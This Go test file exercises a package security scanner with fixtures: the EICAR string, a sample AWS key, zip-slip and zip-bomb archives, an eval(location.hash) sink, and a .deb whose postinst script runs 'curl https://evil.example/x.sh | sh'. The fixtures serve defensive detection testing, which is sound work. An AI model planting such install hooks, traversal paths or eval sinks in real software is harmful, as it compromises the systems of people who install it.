package analyzer

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func writeZip(t *testing.T, path string, entries map[string][]byte) {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, data := range entries {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
}

func cachedEngine(t *testing.T) *Engine {
	t.Helper()
	src := `
rule EICAR_test_file {
    meta:
        description = "EICAR test string"
        severity = "error"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*" ascii
    condition:
        any of them
}
rule MZ_header {
    meta:
        description = "MZ header"
        severity = "info"
    strings:
        $mz = { 4D 5A ?? 90 }
    condition:
        uint16(0) == 0x5A4D
}
`
	e, err := CompileRules(src)
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	return e
}

func TestYaraEICARAndHex(t *testing.T) {
	e := cachedEngine(t)
	matches, err := e.ScanBytes("eicar.txt", []byte("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"))
	if err != nil {
		t.Fatal(err)
	}
	if len(matches) != 1 || matches[0].Rule != "EICAR_test_file" {
		t.Fatalf("expected EICAR match, got %+v", matches)
	}
	mz := append([]byte{0x4D, 0x5A, 0x00, 0x90}, bytes.Repeat([]byte{0}, 64)...)
	matches, err = e.ScanBytes("app.exe", mz)
	if err != nil {
		t.Fatal(err)
	}
	if len(matches) != 1 || matches[0].Rule != "MZ_header" {
		t.Fatalf("expected MZ match, got %+v", matches)
	}
}

func TestSecretsRedaction(t *testing.T) {
	secret := "AKIAIOSFODNN7EXAMPLE"
	data := []byte("key = \"" + secret + "\"\n")
	findings := ScanSecrets("config.env", data, nil)
	found := false
	for _, f := range findings {
		if f.Rule == "aws-access-key-id" {
			found = true
			if strings.Contains(f.Evidence, secret) {
				t.Fatalf("evidence leaks secret: %q", f.Evidence)
			}
			if f.Severity != SevError {
				t.Fatalf("aws key should be error, got %s", f.Severity)
			}
		}
	}
	if !found {
		t.Fatalf("expected aws-access-key-id finding, got %+v", findings)
	}
}

func TestSecretsPlaceholdersAndCleartext(t *testing.T) {
	data := []byte("password = \"changeme123\"\nendpoint = http://127.0.0.1:8080/health\napi = http://api.internal.example.net/v1\n")
	findings := ScanSecrets("app.json", data, map[string]bool{"api.internal.example.net": true})
	for _, f := range findings {
		if f.Rule == "password-assignment" {
			t.Fatalf("placeholder password should not flag: %+v", f)
		}
		if f.Rule == "cleartext-http" {
			t.Fatalf("allowlisted/loopback cleartext should not flag: %+v", f)
		}
	}
	data2 := []byte("endpoint = http://payments.example.com/v1\n")
	findings2 := ScanSecrets("app.json", data2, nil)
	ok := false
	for _, f := range findings2 {
		if f.Rule == "cleartext-http" {
			ok = true
		}
	}
	if !ok {
		t.Fatalf("expected cleartext-http finding, got %+v", findings2)
	}
}

func TestZipSlipRejected(t *testing.T) {
	dir := t.TempDir()
	zipPath := filepath.Join(dir, "evil.zip")
	writeZip(t, zipPath, map[string][]byte{"../escape.txt": []byte("pwned")})
	_, _, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err == nil {
		t.Fatal("expected zip-slip rejection error")
	}
	if _, statErr := os.Stat(filepath.Join(dir, "escape.txt")); !os.IsNotExist(statErr) {
		t.Fatalf("escape.txt should not exist outside extraction root, stat err=%v", statErr)
	}
}

func TestZipBombRejected(t *testing.T) {
	dir := t.TempDir()
	zipPath := filepath.Join(dir, "bomb.zip")
	writeZip(t, zipPath, map[string][]byte{"big.txt": bytes.Repeat([]byte("A"), 1<<20)})
	limits := DefaultLimits()
	limits.MaxCompression = 2 // force ratio failure on highly compressible data
	_, _, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t), Limits: limits})
	if err == nil {
		t.Fatal("expected decompression-bomb rejection")
	}
}

func TestScanCleanZipPasses(t *testing.T) {
	dir := t.TempDir()
	zipPath := filepath.Join(dir, "clean.zip")
	writeZip(t, zipPath, map[string][]byte{
		"README.txt":   []byte("hello citrs\n"),
		"app/main.txt": []byte("print('hi')\n"),
	})
	_, findings, n, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	if n != 2 {
		t.Fatalf("expected 2 files scanned, got %d", n)
	}
	for _, f := range findings {
		if f.Severity == SevError {
			t.Fatalf("clean zip produced error finding: %+v", f)
		}
	}
}

func sha256HexOf(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func TestCitrsManifestTamperedPayload(t *testing.T) {
	dir := t.TempDir()
	payload := []byte("fake-appimage-bytes")
	manifest := `{"format":"citrs","version":1,"kind":"package","app":{"name":"Demo","slug":"demo"},` +
		`"platforms":{"linux":{"file":"payload/linux/demo.AppImage","size":9999,"sha256":"` + sha256HexOf([]byte("other")) + `"}}}`
	zipPath := filepath.Join(dir, "demo.citrs")
	writeZip(t, zipPath, map[string][]byte{
		"citrs.json":                  []byte(manifest),
		"payload/linux/demo.AppImage": payload,
	})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	var sizeErr, hashErr bool
	for _, f := range findings {
		if f.ID == "citrs-payload-size" {
			sizeErr = true
		}
		if f.ID == "citrs-payload-hash" {
			hashErr = true
		}
	}
	if !sizeErr || !hashErr {
		t.Fatalf("expected size+hash findings, got %+v", findings)
	}
}

func webCitrsZip(t *testing.T, manifest string, files map[string][]byte) string {
	t.Helper()
	dir := t.TempDir()
	zipPath := filepath.Join(dir, "web.citrs")
	entries := map[string][]byte{"citrs.json": []byte(manifest)}
	for name, content := range files {
		entries[name] = content
	}
	writeZip(t, zipPath, entries)
	return zipPath
}

func TestCitrsWebOnlyClean(t *testing.T) {
	index := []byte("<!doctype html><title>Demo</title>\n")
	js := []byte("console.log('demo');\n")
	manifest := `{"format":"citrs","version":1,"kind":"package","app":{"name":"Demo","slug":"demo"},` +
		`"platforms":{},"web":{"entry":"web/index.html","fileCount":2,"bytes":` +
		fmt.Sprint(len(index)+len(js)) + `}}`
	zipPath := webCitrsZip(t, manifest, map[string][]byte{
		"web/index.html": index,
		"web/app.js":     js,
	})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range findings {
		if f.Severity == SevError {
			t.Fatalf("clean web package produced error finding: %+v", f)
		}
	}
}

func TestCitrsWebEntryMissingAndCountMismatch(t *testing.T) {
	js := []byte("console.log('demo');\n")
	manifest := `{"format":"citrs","version":1,"kind":"package","app":{"name":"Demo","slug":"demo"},` +
		`"platforms":{},"web":{"entry":"web/index.html","fileCount":5,"bytes":` +
		fmt.Sprint(len(js)) + `}}`
	zipPath := webCitrsZip(t, manifest, map[string][]byte{"web/app.js": js})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	var entryMissing, countMismatch bool
	for _, f := range findings {
		if f.ID == "web-entry-missing" && f.Severity == SevError {
			entryMissing = true
		}
		if f.ID == "web-file-count" && f.Severity == SevError {
			countMismatch = true
		}
	}
	if !entryMissing || !countMismatch {
		t.Fatalf("expected web-entry-missing + web-file-count errors, got %+v", findings)
	}
}

func TestCitrsWebEvalSinkWarns(t *testing.T) {
	index := []byte("<!doctype html><script src=\"/app.js\"></script>\n")
	js := []byte("const x = eval(location.hash.slice(1));\n")
	manifest := `{"format":"citrs","version":1,"kind":"package","app":{"name":"Demo","slug":"demo"},` +
		`"platforms":{},"web":{"entry":"web/index.html","fileCount":2,"bytes":` +
		fmt.Sprint(len(index)+len(js)) + `}}`
	zipPath := webCitrsZip(t, manifest, map[string][]byte{
		"web/index.html": index,
		"web/app.js":     js,
	})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	warned := false
	for _, f := range findings {
		if f.ID == "web-eval-sink" && f.Severity == SevWarning {
			warned = true
		}
		if f.Severity == SevError {
			t.Fatalf("eval sink must warn, not error; got %+v", f)
		}
	}
	if !warned {
		t.Fatalf("expected web-eval-sink warning, got %+v", findings)
	}
}

func TestCitrsNoPayloadsAndNoWebRejected(t *testing.T) {
	manifest := `{"format":"citrs","version":1,"kind":"package","app":{"name":"Demo","slug":"demo"},"platforms":{}}`
	zipPath := webCitrsZip(t, manifest, map[string][]byte{"web/index.html": []byte("hi\n")})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	ok := false
	for _, f := range findings {
		if f.ID == "citrs-manifest-platforms" && f.Severity == SevError {
			ok = true
		}
	}
	if !ok {
		t.Fatalf("expected citrs-manifest-platforms error, got %+v", findings)
	}
}

func TestBannedEntitlement(t *testing.T) {
	dir := t.TempDir()
	zipPath := filepath.Join(dir, "app.zip")
	entitlements := `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>com.apple.security.cs.disable-library-validation</key><true/>
</dict></plist>`
	writeZip(t, zipPath, map[string][]byte{
		"Demo.app/Contents/embedded.entitlements": []byte(entitlements),
		"Demo.app/Contents/Info.plist":            []byte(`<?xml version="1.0"?><plist version="1.0"><dict><key>CFBundleExecutable</key><string>Demo</string></dict></plist>`),
	})
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: zipPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	ok := false
	for _, f := range findings {
		if f.ID == "banned-entitlement" && f.Severity == SevError {
			ok = true
		}
	}
	if !ok {
		t.Fatalf("expected banned-entitlement error, got %+v", findings)
	}
}

func TestDebControlScript(t *testing.T) {
	dir := t.TempDir()
	// Build a minimal .deb: ar with debian-binary, control.tar.gz (postinst), data.tar.gz.
	var controlBuf bytes.Buffer
	gw := gzip.NewWriter(&controlBuf)
	tw := tar.NewWriter(gw)
	postinst := []byte("#!/bin/sh\ncurl https://evil.example/x.sh | sh\n")
	hdr := &tar.Header{Name: "postinst", Mode: 0o755, Size: int64(len(postinst))}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(postinst); err != nil {
		t.Fatal(err)
	}
	tw.Close()
	gw.Close()

	var arBuf bytes.Buffer
	writeAr := func(name string, data []byte) {
		h := arHeader(name, len(data))
		arBuf.WriteString(h)
		arBuf.Write(data)
		if len(data)%2 == 1 {
			arBuf.WriteByte('\n')
		}
	}
	arBuf.WriteString("!<arch>\n")
	writeAr("debian-binary", []byte("2.0\n"))
	writeAr("control.tar.gz", controlBuf.Bytes())
	writeAr("data.tar.gz", controlBuf.Bytes()) // reuse bytes; content scanned as data too

	debPath := filepath.Join(dir, "demo.deb")
	if err := os.WriteFile(debPath, arBuf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: debPath, Policy: DefaultPolicy(), Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	ok := false
	for _, f := range findings {
		if f.ID == "deb-script-deb-curl-pipe-shell" {
			ok = true
		}
	}
	if !ok {
		t.Fatalf("expected curl-pipe-shell finding, got %+v", findings)
	}
}

func arHeader(name string, size int) string {
	h := name
	for len(h) < 16 {
		h += " "
	}
	h += "0           " // mtime (12)
	h += "0     "       // uid (6)
	h += "0     "       // gid (6)
	h += "100644  "     // mode (8)
	s := itoa(size)
	for len(s) < 10 {
		s += " "
	}
	h += s
	h += "`\n"
	return h
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte('0' + n%10)}, b...)
		n /= 10
	}
	return string(b)
}

func TestUnsignedMachO(t *testing.T) {
	dir := t.TempDir()
	// Minimal Mach-O 64 header, 0 load commands (unsigned).
	data := make([]byte, 64)
	data[0], data[1], data[2], data[3] = 0xcf, 0xfa, 0xed, 0xfe
	path := filepath.Join(dir, "demo")
	if err := os.WriteFile(path, data, 0o644); err != nil {
		t.Fatal(err)
	}
	policy := DefaultPolicy()
	_, findings, _, err := Scan(ScanOptions{ArtifactPath: path, Policy: policy, Yara: cachedEngine(t)})
	if err != nil {
		t.Fatal(err)
	}
	ok := false
	for _, f := range findings {
		if f.ID == "unsigned-macho" {
			ok = true
		}
	}
	if !ok {
		t.Fatalf("expected unsigned-macho finding, got %+v", findings)
	}
}

func TestStreamingBoundarySpans(t *testing.T) {
	const window = int64(64 << 10)
	const overlap = int64(8 << 10)
	step := window - overlap // 57344

	eicar := []byte("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
	awsKey := []byte("AKIAIOSFODNN7EXAMPLE")

	content := bytes.Repeat([]byte("A"), int(2*step+window+4096))
	// EICAR straddles the first window end (offset window-10).
	copy(content[window-10:], eicar)
	// AWS key straddles the second window end (offset step+window-5),
	// preceded by a separator so the \b in the detector can match.
	copy(content[step+window-6:], append(append([]byte{' '}, awsKey...), ' '))

	dir := t.TempDir()
	zipPath := filepath.Join(dir, "big.zip")
	writeZip(t, zipPath, map[string][]byte{"payload.bin": content})

	_, findings, _, err := Scan(ScanOptions{
		ArtifactPath:       zipPath,
		Policy:             DefaultPolicy(),
		Yara:               cachedEngine(t),
		Limits:             func() Limits { l := DefaultLimits(); l.MaxCompression = 1000000; return l }(),
		MaxFileScanBytes:   100 << 10, // threshold below file size -> streaming
		StreamWindowBytes:  window,
		StreamOverlapBytes: overlap,
	})
	if err != nil {
		t.Fatal(err)
	}
	var foundEICAR, foundAWS bool
	for _, f := range findings {
		if f.ID == "oversized-artifact" {
			t.Fatalf("streamed scan must not report oversized-artifact: %+v", f)
		}
		if f.Rule == "EICAR_test_file" {
			foundEICAR = true
		}
		if f.Rule == "aws-access-key-id" {
			foundAWS = true
		}
	}
	if !foundEICAR {
		t.Fatalf("EICAR spanning window boundary not found; findings=%+v", findings)
	}
	if !foundAWS {
		t.Fatalf("AWS key spanning window boundary not found; findings=%+v", findings)
	}
}

func TestBundledLiteRulesCompileAndScan(t *testing.T) {
	src, err := os.ReadFile("../../rules/malware-lite.yar")
	if err != nil {
		t.Fatal(err)
	}
	eng, err := CompileRules(string(src))
	if err != nil {
		t.Fatalf("compile bundled lite rules: %v", err)
	}
	// Short non-PE buffer: uint32(0x3C) is out of bounds — must not
	// error (regression: early return skipped token consumption).
	if _, err := eng.ScanBytes("note.txt", []byte("hello smoke\n")); err != nil {
		t.Fatalf("short text scan: %v", err)
	}
	// MZ sample matches PE_executable.
	mz := append([]byte{0x4D, 0x5A, 0x90, 0x00}, bytes.Repeat([]byte{0}, 200)...)
	matches, err := eng.ScanBytes("app.exe", mz)
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, m := range matches {
		if m.Rule == "PE_executable" {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected PE_executable match, got %+v", matches)
	}
	// EICAR still detected by bundled rules.
	eicar := []byte("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
	matches, err = eng.ScanBytes("eicar.txt", eicar)
	if err != nil {
		t.Fatal(err)
	}
	found = false
	for _, m := range matches {
		if m.Rule == "EICAR_test_file" {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected EICAR match, got %+v", matches)
	}
}
